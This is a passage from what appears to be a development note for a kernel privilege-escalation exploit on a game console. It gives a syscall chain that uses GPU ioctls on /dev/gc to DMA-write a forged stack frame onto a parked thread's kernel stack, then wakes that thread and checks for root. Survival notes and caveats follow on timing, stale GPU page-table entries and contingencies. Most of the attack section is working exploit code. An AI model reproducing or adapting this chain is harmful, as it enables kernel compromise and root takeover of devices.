  const gcpath = malloc(16); write_string(gcpath, '/dev/gc');
  const mkib = (cmdbuf) => {
    const ibd = malloc(16); write32(ibd + 0, 0xc0023f00); write64(ibd + 4, cmdbuf); write32(ibd + 0xc, 7);
    const arg = malloc(16); write32(arg + 0, 0); write32(arg + 4, 1); write64(arg + 8, BigInt(ibd)); return arg;
  };
  const argW = mkib(CMDW), argW2 = mkib(CMDW2);
  const iocW = sc(SYSCALL.ioctl, [0, 0xc0108102, argW]);
  const iocW2 = sc(SYSCALL.ioctl, [0, 0xc0108102, argW2]);
  const wkbuf = malloc(16); write64(wkbuf, 0x4141414141414141n);
  const c = [];
  c.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: [{ to: iocW, arg: 0 }, { to: iocW2, arg: 0 }] }));
  c.push(iocW);                                             // plant ENTRY -> [S+0x30]
  c.push(iocW2);                                            // plant BODY  -> [C]
  c.push(st(TSBUF + 0x00n, 0n));
  c.push(st(TSBUF + 0x08n, 100000000n));
  c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                  // GPU-settle: DMA-write lands on the parked kstack BEFORE the wake
  c.push(sc(SYSCALL.write, [PIPEFD + 1, wkbuf, 1]));          // bare pipe wake — thread now wakes on the PLANTED frame
  c.push(st(TSBUF + 0x00n, 0n));
  c.push(st(TSBUF + 0x08n, 300000000n));
  c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                  // 300ms dwell
  c.push(sc(SYSCALL.getuid, [], { store_abs: [DIAG + 0x808n] }));   // root proof (cr_ruid)
  c.push(sc(SYSCALL.cap62_oracle, [0, 0], { store_abs: [DIAG + 0x818n] }));  // cap62 oracle (22=ran)
  c.push(sc(SYSCALL.munmap, [P, SZ]));                        // FIX A: kill the stale userland GPU PTE for P post-reclaim
  return c;
}

```

### Survival notes (verified by inspection)

- **WBUF persists** BATCH2→BATCH3 (MAP_ANON kernel page); the PIVOT-C patches + copy stay put.
- **Parked threads** stay blocked in `select` until the BATCH3 wake, so the reclaimed kstack VAs
  (`S`/`C` from BATCH1's GPU read) remain valid for the BATCH3 plant.
- **Stale GPU PTE** (BATCH1 LATEGPUW) now propagates for 2 passes before the BATCH3 plant — more
  than the 1-pass minimum the set_attr comment requires; fine.
- **Plant→wake timing** unchanged (iocW → 100ms GPU-settle → wake, all in BATCH3).
- **Contingency:** if `WBUF-LANDED=NO`, the socketpair copyout to WBUF does not work — switch the
  copyout target to a plain MAP_ANON scratch, then `st()`/GPU-copy that into WBUF.

## Caveats / open items

- `write(wfd, COPY_SCRATCH, 0x500)` / `read(rfd, WBUF, …)` copy **from/to arena/WBUF addresses**
  — unchanged from the prior design; Main confirms the socketpair carrier works on-console. The
  copyin/copyout address semantics are identical to the old copy block and not introduced here.
- Gate decision is Main's: §Gate OPTION 2 was rev 2/3; rev 4 implements OPTION 1 (3-batch) to
  verify the WBUF copyout, as requested.
